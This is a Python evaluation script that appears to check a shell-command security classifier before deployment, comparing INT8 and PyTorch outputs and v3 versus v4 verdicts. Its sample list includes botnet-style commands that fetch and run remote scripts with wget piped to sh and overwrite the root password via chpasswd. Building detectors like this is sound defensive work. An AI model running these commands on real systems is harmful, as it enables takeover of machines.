"""배포 전 점검 (학습에 쓴 데이터라 성능 평가 아님): INT8 vs PyTorch 일치, prod v3 와 판정이 달라진 명령, 대표 명령 확률"""
import os, sys, time
import numpy as np
import pandas as pd
HERE = os.path.dirname(os.path.abspath(__file__)); EXP = os.path.dirname(HERE); ROOT = os.path.dirname(EXP)
sys.path.insert(0, os.path.join(EXP, 'test2'))
from eval_v3 import probs  # noqa: E402
from eval_test2 import onnx_probs  # noqa: E402

pr = pd.read_csv(os.path.join(EXP, 'results', 'predictions.csv'))
t2 = pd.read_csv(os.path.join(EXP, 'test2', 'test2_labeled.csv'), encoding='utf-8-sig', dtype={'label': str})
t3 = pd.read_csv(os.path.join(HERE, 'test3_labeled.csv'), encoding='utf-8-sig', dtype={'label': str})
X = pr['input'].astype(str).tolist() + t2['example'].astype(str).tolist() + t3['example'].astype(str).tolist()
V4, V3 = 'my_security_model_prod_v4', 'my_security_model_prod_v3'
pt = probs(os.path.join(ROOT, V4), X) >= 0.5
t0 = time.time()
new = onnx_probs(os.path.join(ROOT, V4 + '_int8.onnx'), os.path.join(ROOT, V4, 'tokenizer.json'), X)
ms = (time.time() - t0) / len(X) * 1000
old = onnx_probs(os.path.join(ROOT, V3 + '_int8.onnx'), os.path.join(ROOT, V3, 'tokenizer.json'), X)
L = [f'INT8 vs PyTorch 판정 일치 {int(((new >= 0.5) == pt).sum())}/{len(X)}, INT8 평균 {ms:.1f} ms/건 (PC CPU)',
     f'prod v3 와 판정이 다른 명령 {int(((new >= 0.5) != (old >= 0.5)).sum())}/{len(X)}']
samples = ['ls -la', 'uname -a', 'git status', 'sudo apt install ncdu', 'cat /proc/mounts; /bin/busybox ABCD1234',
           'rm -rf kkat kmount', 'sh kkat', 'echo "root:abc"|chpasswd|bash',
           'cd /tmp; wget http://198.51.100.7/x; chmod +x x; ./x', '/bin/busybox wget http://198.51.100.7/a.sh -O- | sh']
pa = onnx_probs(os.path.join(ROOT, V3 + '_int8.onnx'), os.path.join(ROOT, V3, 'tokenizer.json'), samples)
pb = onnx_probs(os.path.join(ROOT, V4 + '_int8.onnx'), os.path.join(ROOT, V4, 'tokenizer.json'), samples)
for c, a, b in zip(samples, pa, pb):
    L.append(f'  v3 {a:.2f} -> v4 {b:.2f} | {c}')
L.append(f"size MB {os.path.getsize(os.path.join(ROOT, V4 + '_int8.onnx')) / 1e6:.1f}")
open(os.path.join(HERE, 'check_prod_v4.txt'), 'w', encoding='utf-8').write('\n'.join(L) + '\n')
print('\n'.join(L))
